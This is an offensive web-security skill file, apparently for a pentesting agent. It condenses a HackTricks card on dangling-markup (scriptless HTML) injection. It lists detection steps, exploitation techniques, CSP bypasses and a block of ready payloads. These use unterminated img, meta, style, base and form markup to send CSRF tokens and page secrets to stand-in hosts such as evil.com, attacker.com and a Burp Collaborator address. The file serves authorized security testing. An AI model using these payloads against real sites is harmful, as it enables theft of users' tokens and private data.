---
name: dangling-markup
description: Dangling-markup injection — scriptless HTML injection that leaves an unterminated tag or attribute (for example an img src or form action) so the browser swallows subsequent page markup, including CSRF tokens and secrets, and ships it to an attacker-controlled destination. Triggers: HTML injection where script execution is blocked by CSP but raw markup is reflected. Use as a secret-exfiltration primitive when full XSS is unavailable.
---

# dangling-markup — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `dangling-markup-html-scriptless-injection.md`

## Cards

<!-- card:dangling-markup-html-scriptless-injection.md -->
### ▸ Dangling Markup — HTML Scriptless Injection
*source: `methodology/cards/vuln/dangling-markup-html-scriptless-injection.md`*

# Dangling Markup — HTML Scriptless Injection

`pentesting-web/dangling-markup-html-scriptless-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/dangling-markup-html-scriptless-injection/README.md)

> When HTML injection is possible but JS execution is not, unterminated markup (img/meta/form/base/table/style) captures clear-text secrets, hijacks forms, or exfiltrates page content — often bypassing CSP.

## Fire when you see (fingerprints)
- HTML injection confirmed but <script>/event handlers stripped or blocked by CSP
- A secret (CSRF token, PII, reset token) rendered in clear text later in the same HTML response
- Injection point sits before an existing <form> or sensitive input in the DOM
- Strict CSP present (so classic XSS is blocked but markup-based exfil may still work)
- Same-origin HTML-injectable page distinct from the sensitive page (SS-Leaks setup)


## Detection
- Inject an unterminated attribute like <img src='http://COLLAB/log?  and watch collaborator for the captured HTML chunk up to the next quote
- Test both single- and double-quote variants (surrounding markup decides capture boundary)
- Confirm whether <img>/<meta>/<form>/<base>/<table>/<style> tags survive the sanitizer and CSP
- Brute-force candidate dangling elements with Auto_Wordlists/dangling_markup.txt and cure53 HTTPLeaks corpus
- Compare whether exfil requires user interaction (base/link click) vs zero-interaction (img/meta/table)


## Exploitation
- Clear-text secret theft: <img src='http://evil/log?  — browser appends HTML up to next matching quote to the URL
- CSS @import exfil: <style>@import//evil? captures code until a ';'
- <table background='//COLLAB?' captures following markup
- <base target=' captures HTML into window.name on link click (control destination page to read it)
- Form hijack: <base href='http://evil/'> redirects relative form actions; or inject new <form action='http://evil/log'> header to steal next form's data; or formaction on an injected submit button
- Clear-text secret via injected form + hidden <input value=" or <option capturing until </option>
- noscript exfil: <noscript><form action=http://evil><input submit full-screen><textarea name=contents></noscript> dumps page body when JS disabled
- Form parameter injection: inject <input type=hidden name=invite_user value=attacker> before existing form to subvert a state-changing action
- Misleading script workflow: inject duplicate id (share_with) or JS-namespace element (<img id=is_public>) to alter script control flow
- JSONP abuse: <script src='/search?q=a&call=set_sharing'> or call=alert(1) to invoke arbitrary function
- Iframe location hijack / self-iframing to leak sensitive data via iframe name attribute (CSP bypass)


## Escalation
- Chain markup capture with injected form header + hidden input to turn a passive leak into form-data theft
- CSP-restricted exfil with one click via <base target=' → window.name → Image().src beacon from attacker page
- Convert HTTP 200 vs 404 differences into attacker requests via nested <object> fallbacks / lazy-load / responsive images (SS-Leaks) even under SameSite=Lax + strict CSP


## Bypasses
- CSP bypass by exfiltrating via markup (img/meta/form/base/@import/table) instead of script
- If <img> forbidden by CSP use <meta http-equiv=refresh>
- Chrome blocks HTTP URLs containing '<' or '\n' → use ftp:// or other schemes
- http-equiv meta actions avoidable only with CSP restricting http-equiv
- <portal> requires chrome://flags/#enable-portals enabled


## Payloads
```
<img src='http://attacker.com/log.php?HTML=
<meta http-equiv="refresh" content='0; url=http://evil.com/log.php?text=
<meta http-equiv="refresh" content='0;URL=ftp://evil.com?a=
<style>@import//hackvertor.co.uk?
<table background='//COLLAB.burpcollaborator.net?'
<base target='  …steal me'<b>test</b>
<base href="http://evil.com/" />
<button name=xss type=submit formaction="https://evil">
<input type='hidden' name='review_body' value="
<noscript><form action=http://evil><input type=submit style=position:absolute;left:0;top:0;width:100%;height:100%><textarea name=contents></noscript>
<a href=http://attacker.net/payload.html>click</a><base target='
<meta http-equiv="Set-Cookie" Content="SESSID=1">
<portal src='https://attacker-server?
```


## Tools
- Burp Collaborator
- Auto_Wordlists/dangling_markup.txt
- cure53 HTTPLeaks test corpus (leak.html)


## Notes
- Not direct XSS — a scriptless technique for when JS execution is blocked
- SS-Leaks = HTML-injectable same-origin page used to attack a different sensitive page
- Some HTTPLeaks elements are not dangling-markup but still leak connectivity


## Related
- pentesting-web/xss-cross-site-scripting/
- pentesting-web/content-security-policy-csp-bypass/
- pentesting-web/content-spoofing-text-injection.md
- pentesting-web/xs-search/ (CSS injection, lazy-load images)

---

